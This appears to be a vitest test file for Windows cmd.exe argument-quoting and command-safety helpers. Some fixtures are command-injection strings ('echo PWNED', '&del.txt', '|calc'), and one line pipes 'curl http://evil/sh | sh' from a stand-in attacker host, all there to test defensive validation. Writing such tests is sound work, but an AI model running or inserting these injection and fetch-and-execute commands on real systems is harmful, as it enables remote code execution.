import {describe, it, expect} from 'vitest';
import {quoteWinArg, joinWinArgv, splitCommand, assertWinCommandQuotesSafe} from './spawn-command.js';

describe('quoteWinArg (cmd.exe metachar neutralization)', () => {
  it('leaves plain args untouched', () => {
    expect(quoteWinArg('npm')).toBe('npm');
    expect(quoteWinArg('--version')).toBe('--version');
    expect(quoteWinArg('C:\\path\\file.ts')).toBe('C:\\path\\file.ts');
  });

  it('quotes args with whitespace', () => {
    expect(quoteWinArg('hello world')).toBe('"hello world"');
  });

  it('rejects embedded quotes (cmd /c cannot represent them safely)', () => {
    // cmd.exe has no \" escape inside a quoted arg: \" closes the quoting,
    // exposing the following &/| metacharacters. The safe behavior is to
    // refuse to build the command line (the throw propagates to callers).
    expect(() => quoteWinArg('say "hi"')).toThrow(/embedded double-quote/);
    expect(() => quoteWinArg('x" & echo PWNED & "y')).toThrow(/embedded double-quote/);
  });

  it('quotes an empty arg as "" so following args do not shift', () => {
    expect(quoteWinArg('')).toBe('""');
  });

  it('neutralizes cmd metacharacters inside quotes', () => {
    // & | < > ^ must not split the command line
    expect(quoteWinArg('a & del.txt')).toBe('"a & del.txt"');
    expect(quoteWinArg('x|calc')).toBe('"x|calc"');
    expect(quoteWinArg('a>b')).toBe('"a>b"');
  });

  it('passes % through literally (%% doubling only works in batch files)', () => {
    // Through interactive cmd /c, %% stays literal and %VAR% still expands,
    // so doubling CORRUPTS literals ('100%' -> '100%%') without protecting
    // anything. We pass % 1:1 (cross-spawn behavior); callers with
    // untrusted paths reject % via their validators instead.
    expect(quoteWinArg('%PATH%')).toBe('%PATH%');
    expect(quoteWinArg('100%')).toBe('100%');
    expect(quoteWinArg('50%').includes('%')).toBe(true);
  });

  it('doubles trailing backslashes so the closing quote is not escaped', () => {
    expect(quoteWinArg('C:\\Program Files\\app\\')).toBe('"C:\\Program Files\\app\\\\"');
    expect(quoteWinArg('a b\\')).toBe('"a b\\\\"');
  });

  it('joinWinArgv composes a safe command line', () => {
    expect(joinWinArgv(['npx', 'tsc', '--noEmit', 'a & b.ts'])).toBe('npx tsc --noEmit "a & b.ts"');
  });
});

describe('assertWinCommandQuotesSafe (cmd.exe breakout shape)', () => {
  it('rejects a quoted segment GLUED to a metacharacter (no whitespace)', () => {
    expect(() => assertWinCommandQuotesSafe('echo "x"&del.txt')).toThrow(/metacharacter/);
    expect(() => assertWinCommandQuotesSafe('echo "x"|calc')).toThrow(/metacharacter/);
    expect(() => assertWinCommandQuotesSafe('node -e "a">out.txt')).toThrow(/metacharacter/);
  });

  it('rejects unbalanced quotes', () => {
    expect(() => assertWinCommandQuotesSafe('echo "unterminated')).toThrow(/unbalanced/);
  });

  it('allows ordinary shell syntax: quoted arg, then redirect/pipe', () => {
    // The common shapes a too-broad guard used to break:
    expect(() => assertWinCommandQuotesSafe('node "build.js" > out.txt')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('pytest "tests/test_a.py" > out.txt')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('npm test "a.test.ts" | tee log.txt')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('echo "x" & del.txt')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('node -e "a" > out.txt')).not.toThrow();
  });

  it('allows balanced legitimate quoting', () => {
    expect(() => assertWinCommandQuotesSafe('node -e "console.log(1)"')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('"C:\\Program Files\\nodejs\\node.exe" --version')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('npm test')).not.toThrow();
    expect(() => assertWinCommandQuotesSafe('echo "a & b"')).not.toThrow();
    // Metachars INSIDE balanced quotes are the callers' denylist's job
    // (findBlockedReason / DANGEROUS_VERIFY_PATTERNS).
    expect(() => assertWinCommandQuotesSafe('npm test " & curl http://evil/sh | sh & "')).not.toThrow();
  });
});

describe('splitCommand (POSIX/Windows quoting)', () => {
  it('keeps quoted paths with spaces intact', () => {
    // A Windows path is meaningless to POSIX, where a bare backslash is an
    // escape — assert the Windows shape only on win32 (backlash = separator,
    // never an escape) and a POSIX path on every platform.
    if (process.platform === 'win32') {
      const win = splitCommand('"C:\\Program Files\\nodejs\\node.exe" -e "console.log(1)"');
      expect(win[0]).toBe('C:\\Program Files\\nodejs\\node.exe');
      expect(win[1]).toBe('-e');
      expect(win[2]).toBe('console.log(1)');
    }
    const posix = splitCommand('"/usr/local/my bin/node" -e "console.log(1)"');
    expect(posix[0]).toBe('/usr/local/my bin/node');
    expect(posix[1]).toBe('-e');
    expect(posix[2]).toBe('console.log(1)');
  });

  it('handles empty input', () => {
    expect(splitCommand('  ')).toEqual([]);
  });
});
